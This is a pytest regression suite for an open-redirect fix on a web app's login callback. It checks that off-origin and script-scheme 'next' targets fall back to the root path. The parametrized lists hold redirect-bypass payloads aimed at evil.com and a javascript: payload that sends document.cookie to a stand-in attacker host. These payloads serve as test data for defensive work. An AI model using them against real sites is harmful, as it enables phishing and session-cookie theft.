"""
H-08 — Open Redirect regression tests.

Old: `redirect(request.args.get('next'))`. A link like
  https://tasks.company.com/auth/callback?next=https://evil.com/fake-login
IS the real domain — passes hover-check, passes link scanners. Victim lands
on attacker's credential-harvesting clone.

Fix: is_safe_redirect_target() resolves the candidate against the current
origin and accepts only same-netloc http/https. Rejected → fall through to `/`.
"""
import pytest


# ─── External redirects blocked ──────────────────────────────────────────────

@pytest.mark.parametrize("evil_next", [
    "https://evil.com/login",
    "http://evil.com",
    "https://evil.com",
    "//evil.com",                          # protocol-relative
    "//evil.com/fake-login",
    "///evil.com",                         # triple-slash variant
    "https://tasks.company.com.evil.com",  # subdomain trick
    "https://tasks.company.com@evil.com",  # userinfo trick
    " //evil.com",                         # leading-space
    "/\t/evil.com",                        # tab separator
    "/\\evil.com",                         # backslash → some browsers → //
    "\\/evil.com",
    "https:evil.com",                      # scheme without //
])
def test_external_redirect_falls_through_to_root(client, evil_next):
    """Any off-origin target → redirect to `/` instead."""
    resp = client.get('/auth/callback', query_string={'next': evil_next})
    assert resp.status_code in (301, 302, 303, 307, 308)
    location = resp.headers['Location']
    # Must NOT point at evil.com
    assert 'evil.com' not in location
    # Must point at root on our own origin
    assert location == '/' or location.endswith('://localhost/') or \
           location.rstrip('/').endswith('localhost'), \
        f"unexpected redirect target: {location!r}"


@pytest.mark.parametrize("dangerous", [
    "javascript:alert(document.cookie)",
    "javascript:fetch('//evil/'+document.cookie)",
    "data:text/html,<script>alert(1)</script>",
    "vbscript:msgbox(1)",
    "JaVaScRiPt:alert(1)",                 # case games
])
def test_non_http_scheme_rejected(client, dangerous):
    """javascript:, data:, vbscript: — scheme check rejects all of them."""
    resp = client.get('/auth/callback', query_string={'next': dangerous})
    location = resp.headers['Location']
    assert 'javascript:' not in location.lower()
    assert 'data:' not in location.lower()
    assert 'vbscript:' not in location.lower()
    assert location == '/' or location.endswith('/')


# ─── Same-origin redirects allowed ───────────────────────────────────────────

@pytest.mark.parametrize("safe_next", [
    "/",
    "/tasks",
    "/tasks/search?q=hello",
    "/profile/1",
    "/tasks#section",
])
def test_same_origin_relative_path_allowed(client, safe_next):
    """Relative paths on our own origin are the legitimate use case."""
    resp = client.get('/auth/callback', query_string={'next': safe_next})
    assert resp.status_code in (301, 302, 303, 307, 308)
    location = resp.headers['Location']
    # The relative path was preserved (possibly absolutized to our origin)
    # Extract just the path portion for comparison
    from urllib.parse import urlparse
    loc_path = urlparse(location).path or '/'
    expected_path = urlparse(safe_next).path or '/'
    assert loc_path == expected_path, \
        f"expected path {expected_path!r}, got {loc_path!r} (full: {location!r})"


def test_default_next_is_root(client):
    """No ?next= param → `/`."""
    resp = client.get('/auth/callback')
    assert resp.headers['Location'] in ('/', 'http://localhost/')


def test_empty_next_is_root(client):
    resp = client.get('/auth/callback', query_string={'next': ''})
    location = resp.headers['Location']
    assert location == '/' or location.endswith('/')


# ─── is_safe_redirect_target unit tests ──────────────────────────────────────

def test_safe_redirect_helper_logic(app):
    """Exercise the helper directly against a known request context."""
    from utils import is_safe_redirect_target

    with app.test_request_context('/', base_url='http://tasks.local'):
        # Same origin — allowed
        assert is_safe_redirect_target('/tasks') is True
        assert is_safe_redirect_target('/') is True
        assert is_safe_redirect_target('/a/b/c?x=1') is True
        assert is_safe_redirect_target('http://tasks.local/x') is True

        # Different origin — rejected
        assert is_safe_redirect_target('http://evil.com') is False
        assert is_safe_redirect_target('https://evil.com') is False
        assert is_safe_redirect_target('//evil.com') is False
        assert is_safe_redirect_target('//evil.com/path') is False

        # Dangerous schemes — rejected
        assert is_safe_redirect_target('javascript:alert(1)') is False
        assert is_safe_redirect_target('data:text/html,x') is False

        # Backslash variants — rejected
        assert is_safe_redirect_target('/\\evil.com') is False
        assert is_safe_redirect_target('\\evil.com') is False

        # Edge cases — rejected (fail closed)
        assert is_safe_redirect_target('') is False
        assert is_safe_redirect_target(None) is False


def test_safe_redirect_different_port_rejected(app):
    """Same host, different port → different origin → rejected. Prevents
    pivoting to another service on the same box."""
    from utils import is_safe_redirect_target
    with app.test_request_context('/', base_url='http://tasks.local:5000'):
        assert is_safe_redirect_target('http://tasks.local:6379/') is False
        assert is_safe_redirect_target('http://tasks.local:5000/x') is True
